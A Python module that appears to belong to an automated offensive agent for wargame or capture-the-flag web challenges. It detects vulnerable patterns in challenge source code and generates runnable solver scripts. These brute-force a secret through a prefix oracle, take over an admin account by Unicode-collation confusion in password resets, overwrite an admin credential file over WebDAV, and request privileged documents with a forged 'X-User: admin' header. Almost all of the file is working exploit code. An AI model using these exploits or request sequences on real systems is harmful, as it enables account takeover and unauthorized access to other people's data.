from __future__ import annotations

import ast
import hashlib
import json
import re
import shlex
import string
from typing import Any, Callable
from urllib.parse import urljoin


def probe_paths() -> list[str]:
    return ["/flag.php", "/flag", "/flag.txt", "/admin.php"]


def extract_first_http_url(text: str) -> str:
    match = re.search(r"https?://[^\s\"'<>]+", str(text or ""))
    if not match:
        return ""
    return match.group(0).rstrip(".,);]")


def charset_from_source_expr(expr: str) -> str:
    tokens = [token.strip() for token in str(expr or "").split("+")]
    chars = ""
    for token in tokens:
        token = token.strip()
        if token == "string.ascii_lowercase":
            chars += string.ascii_lowercase
        elif token == "string.ascii_uppercase":
            chars += string.ascii_uppercase
        elif token == "string.ascii_letters":
            chars += string.ascii_letters
        elif token == "string.digits":
            chars += string.digits
        elif token.startswith(("'", '"')) and token.endswith(("'", '"')):
            try:
                parsed = ast.literal_eval(token)
            except Exception:
                parsed = ""
            if isinstance(parsed, str):
                chars += parsed
    return "".join(dict.fromkeys(chars))


def detect_prefix_oracle_spec(text: str) -> dict[str, Any] | None:
    source = str(text or "")
    form_vars = {
        var: field
        for var, field in re.findall(
            r"(\w+)\s*=\s*request\.form\.get\(\s*['\"]([^'\"]+)['\"]",
            source,
        )
    }
    if not form_vars:
        return None

    prefix_match = re.search(
        r"\b(\w+)\s*\[\s*0\s*:\s*len\(\s*(\w+)\s*\)\s*\]\s*==\s*\2\b",
        source,
    )
    if not prefix_match:
        return None
    secret_var, prefix_var = prefix_match.groups()
    prefix_field = form_vars.get(prefix_var)
    if not prefix_field:
        return None

    full_match = re.search(rf"\b{re.escape(prefix_var)}\s*==\s*{re.escape(secret_var)}\b", source)
    if not full_match:
        return None

    password_var = ""
    int_var = ""
    for candidate_var, candidate_int in re.findall(r"\b(\w+)\s*==\s*str\(\s*(\w+)\s*\)", source):
        if candidate_var in form_vars:
            password_var = candidate_var
            int_var = candidate_int
            break
    password_field = form_vars.get(password_var)
    if not password_field or not int_var:
        return None

    range_match = re.search(rf"\b{re.escape(int_var)}\s*=\s*random\.randint\(\s*(\d+)\s*,\s*(\d+)\s*\)", source)
    if not range_match:
        return None
    int_min, int_max = int(range_match.group(1)), int(range_match.group(2))
    if int_min > int_max or int_max - int_min > 10000:
        return None

    append_match = re.search(
        rf"for\s+\w+\s+in\s+range\(\s*(\d+)\s*\):\s*{re.escape(secret_var)}\s*\+=\s*(?:str\()?random\.choice\((\w+)\)\)?",
        source,
        flags=re.DOTALL,
    )
    if not append_match:
        return None
    secret_length = int(append_match.group(1))
    charset_var = append_match.group(2)
    if secret_length <= 0 or secret_length > 12:
        return None

    charset = ""
    assignment = re.search(rf"\b{re.escape(charset_var)}\s*=\s*([^\n#]+)", source)
    if assignment:
        charset = charset_from_source_expr(assignment.group(1).strip())
    if not charset or len(charset) > 128:
        return None

    return {
        "kind": "prefix_oracle",
        "prefix_field": prefix_field,
        "password_field": password_field,
        "charset": charset,
        "length": secret_length,
        "int_min": int_min,
        "int_max": int_max,
    }


def oracle_solver_script(web_target: str, spec: dict[str, Any]) -> str:
    return f"""import re
import string
import sys

import requests

url = {web_target!r}
prefix_field = {str(spec["prefix_field"])!r}
password_field = {str(spec["password_field"])!r}
chars = {str(spec["charset"])!r}
target_length = {int(spec["length"])!r}
password_min = {int(spec["int_min"])!r}
password_max = {int(spec["int_max"])!r}
candidate = ""
session = requests.Session()
print("[sage-poc] source-derived prefix oracle start")
for pos in range(target_length):
    for ch in chars:
        probe = candidate + ch
        response = session.post(url, data={{prefix_field: probe, password_field: str(password_min)}}, timeout=5)
        lowered = response.text.lower()
        if "good" in lowered or re.search(r"(?:dh|flag)\\{{[^}}]+\\}}", response.text, re.IGNORECASE):
            candidate = probe
            print(f"[sage-poc] prefix[{{pos}}]={{candidate}}")
            break
    else:
        print("[sage-poc] prefix search failed", file=sys.stderr)
        raise SystemExit(2)

for password in range(password_min, password_max + 1):
    response = session.post(url, data={{prefix_field: candidate, password_field: str(password)}}, timeout=5)
    match = re.search(r"(?:dh|flag)\\{{[^}}]+\\}}", response.text, re.IGNORECASE)
    if match:
        print(f"[sage-poc] {{prefix_field}}={{candidate}}")
        print(f"[sage-poc] {{password_field}}={{password}}")
        print(f"[sage-poc] flag={{match.group(0)}}")
        raise SystemExit(0)

print("[sage-poc] integer search failed", file=sys.stderr)
raise SystemExit(2)
"""


def oracle_solver_step(web_target: str, spec: dict[str, Any], artifact_root: str, planner_rationale: str) -> dict:
    script = oracle_solver_script(web_target, spec)
    return {
        "tool": "agent_shell",
        "target": web_target,
        "params": {
            "command": f"python3 -c {shlex.quote(script)}",
            "workdir": artifact_root,
            "sage_solver": str(spec.get("kind", "source_oracle")),
        },
        "time_based": True,
        "planner_source": "heuristic",
        "planner_rationale": planner_rationale,
    }


def source_oracle_solver_seen(completed: set[str], pending: set[str]) -> bool:
    haystack = "\n".join(str(item) for item in [*completed, *pending])
    return "sage_solver" in haystack or "source-derived prefix oracle" in haystack


def solver_seen(completed: set[str], pending: set[str], solver_kind: str) -> bool:
    haystack = "\n".join(str(item) for item in [*completed, *pending])
    return solver_kind in haystack


def detect_collation_reset_spec(text: str) -> dict[str, Any] | None:
    source = str(text or "")
    if not all(token in source for token in ["db_get_user_by_username", "db_create_reset_token", "inbox_post"]):
        return None
    if not re.search(r"users\s*=\s*\{", source) or "session[" not in source:
        return None
    if "password" not in source.lower() or "change-password" not in source:
        return None

    route_paths = re.findall(r"@app\.route\(\s*['\"]([^'\"]+)['\"]", source)
    signup_paths = [path for path in route_paths if "signup" in path.lower()]
    login_paths = [path for path in route_paths if "login" in path.lower()]
    mypage_paths = [path for path in route_paths if "mypage" in path.lower()]
    request_reset_paths = [
        path
        for path in route_paths
        if "request" in path.lower() and ("password" in path.lower() or "reset" in path.lower())
    ]
    if not signup_paths or len(login_paths) < 2 or len(mypage_paths) < 2 or not request_reset_paths:
        return None

    reset_match = re.search(r"@app\.route\(\s*['\"](/v2/change-password/<[^>]+>)['\"]", source)
    if not reset_match:
        reset_match = re.search(r"@app\.route\(\s*['\"]([^'\"]*change-password/<[^>]+>)['\"]", source)
    if not reset_match:
        return None

    confused_reset = re.search(
        r"db_create_reset_token\([\s\S]*?username\s*=\s*db_get_user_by_username\(\s*(\w+)\s*\)\s*\[[^\]]*username[^\]]*\]",
        source,
        flags=re.DOTALL,
    )
    if not confused_reset:
        return None
    input_var = confused_reset.group(1)
    if not re.search(rf"inbox_post\(\s*{re.escape(input_var)}\s*,", source):
        return None

    privileged = ""
    for pattern in [
        r"inbox_post\(\s*['\"]([^'\"]+)['\"]\s*,[^)]*readline",
        r"inbox_post\(\s*['\"]([^'\"]+)['\"]\s*,[^)]*(?:FLAG|flag)",
        r"['\"]([^'\"]*(?:admin|root)[^'\"]*)['\"]\s*:",
        r"INSERT\s+INTO\s+users\s*\([^)]*username[^)]*\)\s*VALUES\s*\(\s*['\"]([^'\"]+)['\"]",
    ]:
        match = re.search(pattern, source, flags=re.IGNORECASE | re.DOTALL)
        if match:
            privileged = match.group(1)
            break
    if not privileged or len(privileged) > 64:
        privileged = "admin"

    return {
        "kind": "collation_reset_confusion",
        "privileged_username": privileged,
        "v1_signup": signup_paths[0],
        "v1_login": login_paths[0],
        "v1_mypage": mypage_paths[0],
        "v2_request_reset": request_reset_paths[-1],
        "v2_login": login_paths[-1],
        "v2_mypage": mypage_paths[-1],
        "v2_change_prefix": reset_match.group(1).split("<", 1)[0],
    }


def collation_reset_solver_script(web_target: str, spec: dict[str, Any]) -> str:
    return f"""import random
import re
import string
import sys
from urllib.parse import urlparse

import requests

base = {web_target.rstrip('/')!r}
parsed_base = urlparse(base)
origin = f"{{parsed_base.scheme}}://{{parsed_base.netloc}}" if parsed_base.netloc else base.rstrip("/")
privileged = {str(spec["privileged_username"])!r}
v1_signup = {str(spec["v1_signup"])!r}
v1_login = {str(spec["v1_login"])!r}
v1_mypage = {str(spec["v1_mypage"])!r}
v2_request_reset = {str(spec["v2_request_reset"])!r}
v2_login = {str(spec["v2_login"])!r}
v2_mypage = {str(spec["v2_mypage"])!r}
v2_change_prefix = {str(spec["v2_change_prefix"])!r}

folds = {{
    "a": ["á", "à", "â", "ä", "ã", "å", "ā", "ă", "ą"],
    "c": ["ç", "ć", "č"],
    "e": ["é", "è", "ê", "ë", "ē", "ĕ", "ė", "ę", "ě"],
    "i": ["í", "ì", "î", "ï", "ī", "ĭ", "į"],
    "n": ["ñ", "ń"],
    "o": ["ó", "ò", "ô", "ö", "õ", "ø", "ō", "ŏ", "ő"],
    "s": ["ś", "š", "ş"],
    "u": ["ú", "ù", "û", "ü", "ū", "ŭ", "ů", "ű", "ų"],
    "y": ["ý", "ÿ"],
    "z": ["ź", "ž", "ż"],
}}

def url(path):
    if path.startswith("/"):
        return origin + path
    return origin + "/" + path

def variants(name):
    seen = set()
    for idx, ch in enumerate(name):
        for repl in folds.get(ch.lower(), []):
            candidate = name[:idx] + repl + name[idx + 1:]
            if candidate != name and candidate not in seen:
                seen.add(candidate)
                yield candidate
    chars = list(name)
    for first_idx, first in enumerate(chars):
        for first_repl in folds.get(first.lower(), [])[:3]:
            for second_idx in range(first_idx + 1, len(chars)):
                for second_repl in folds.get(chars[second_idx].lower(), [])[:2]:
                    candidate = name[:first_idx] + first_repl + name[first_idx + 1:second_idx] + second_repl + name[second_idx + 1:]
                    if candidate != name and candidate not in seen:
                        seen.add(candidate)
                        yield candidate

def extract_reset_path(html):
    pattern = re.escape(v2_change_prefix) + r"[A-Za-z0-9_-]+"
    paths = re.findall(pattern, html)
    return paths[-1] if paths else ""

print("[sage-poc] source-derived collation reset-confusion start")
for alias in variants(privileged):
    password = "SagePw" + "".join(random.choice(string.ascii_letters + string.digits) for _ in range(14))
    new_password = "SageNew" + "".join(random.choice(string.ascii_letters + string.digits) for _ in range(18))
    session = requests.Session()
    try:
        print(f"[sage-poc] trying_alias={{alias}}")
        session.post(url(v1_signup), data={{"username": alias, "password": password}}, allow_redirects=True, timeout=8)
        login = session.post(url(v1_login), data={{"username": alias, "password": password}}, allow_redirects=True, timeout=8)
        if "Invalid username or password" in login.text:
            continue
        session.post(url(v2_request_reset), data={{"username": alias}}, allow_redirects=False, timeout=8)
        inbox = session.get(url(v1_mypage), timeout=8).text
        reset_path = extract_reset_path(inbox)
        if not reset_path:
            continue
        session.post(url(reset_path), data={{"new_password": new_password, "confirm_password": new_password}}, allow_redirects=False, timeout=8)
        admin = requests.Session()
        admin_login = admin.post(url(v2_login), data={{"username": privileged, "password": new_password}}, allow_redirects=True, timeout=8)
        if "Invalid username or password" in admin_login.text:
            continue
        page = admin.get(url(v2_mypage), timeout=8).text
    except requests.RequestException:
        continue
    match = re.search(r"(?:DH|flag)\\{{[^}}\\s<]+\\}}", page, re.IGNORECASE)
    if match:
        print(f"[sage-poc] alias={{alias}}")
        print(f"[sage-poc] username={{privileged}}")
        print(f"[sage-poc] password={{new_password}}")
        print(f"[sage-poc] flag={{match.group(0)}}")
        raise SystemExit(0)

print("[sage-poc] collation reset-confusion exploit failed", file=sys.stderr)
raise SystemExit(2)
"""


def collation_reset_solver_step(web_target: str, spec: dict[str, Any], artifact_root: str, planner_rationale: str) -> dict:
    script = collation_reset_solver_script(web_target, spec)
    return {
        "tool": "agent_shell",
        "target": web_target,
        "params": {
            "command": f"python3 -c {shlex.quote(script)}",
            "workdir": artifact_root,
            "sage_solver": str(spec.get("kind", "source_collation_reset")),
        },
        "time_based": True,
        "planner_source": "heuristic",
        "planner_rationale": planner_rationale,
    }


def source_directed_webdav_followups(
    next_steps: list[dict],
    push_http: Callable[[list[dict], str, dict], None],
    web_target: str,
    tags: set[str],
    profile: str,
    kg_values_by_type: dict[str, list[str]],
) -> None:
    if "wargame" not in tags and profile != "exploit":
        return
    source_hints = kg_values_by_type.get("source_hint", [])
    credential_hints = kg_values_by_type.get("credential", [])
    dav_paths = [
        value.split(":", 1)[1]
        for value in source_hints
        if value.startswith("webdav_enabled:")
    ]
    if not dav_paths:
        return
    admin_hash_records = [
        value
        for value in credential_hints
        if value.startswith("sha256:admin:")
    ]
    if not admin_hash_records:
        return
    dav_path = dav_paths[0] or "/"
    if not dav_path.startswith("/"):
        dav_path = "/" + dav_path
    new_password = "SageWargame!2026"
    new_hash = hashlib.sha256(new_password.encode("utf-8")).hexdigest()
    overwrite_path = urljoin(web_target.rstrip("/") + "/", dav_path.strip("/") + "/admin.json")
    login_url = urljoin(web_target.rstrip("/") + "/", "login.php")
    push_http(
        next_steps,
        web_target,
        {
            "sequence": [
                {
                    "method": "PUT",
                    "url": overwrite_path,
                    "headers": {"Content-Type": "application/json"},
                    "data": json.dumps({"id": "admin", "password": new_hash}, ensure_ascii=True),
                },
                {
                    "method": "POST",
                    "url": login_url,
                    "data": {"username": "admin", "password": new_password},
                },
                {
                    "method": "GET",
                    "path": "/flag.php",
                    "params": {"_sage_auth_probe": "1"},
                },
            ]
        },
    )


def privileged_document_followups(
    next_steps: list[dict],
    push_http: Callable[[list[dict], str, dict], None],
    observations: list[dict],
    web_target: str,
    tags: set[str],
    profile: str,
) -> None:
    if "wargame" not in tags and profile != "exploit":
        return
    ids: list[str] = []
    for item in observations:
        if str(item.get("type", "")) != "exposure":
            continue
        value = str(item.get("value", "") or "")
        if not value.startswith("privileged_document_id:"):
            continue
        doc_id = value.split(":", 1)[1].strip()
        if doc_id and doc_id not in ids:
            ids.append(doc_id)
    for doc_id in ids[:3]:
        push_http(
            next_steps,
            web_target,
            {
                "method": "GET",
                "path": f"/doc/{doc_id}",
                "headers": {
                    "X-User": "admin",
                    "Referer": urljoin(web_target.rstrip("/") + "/", "share"),
                },
            },
        )
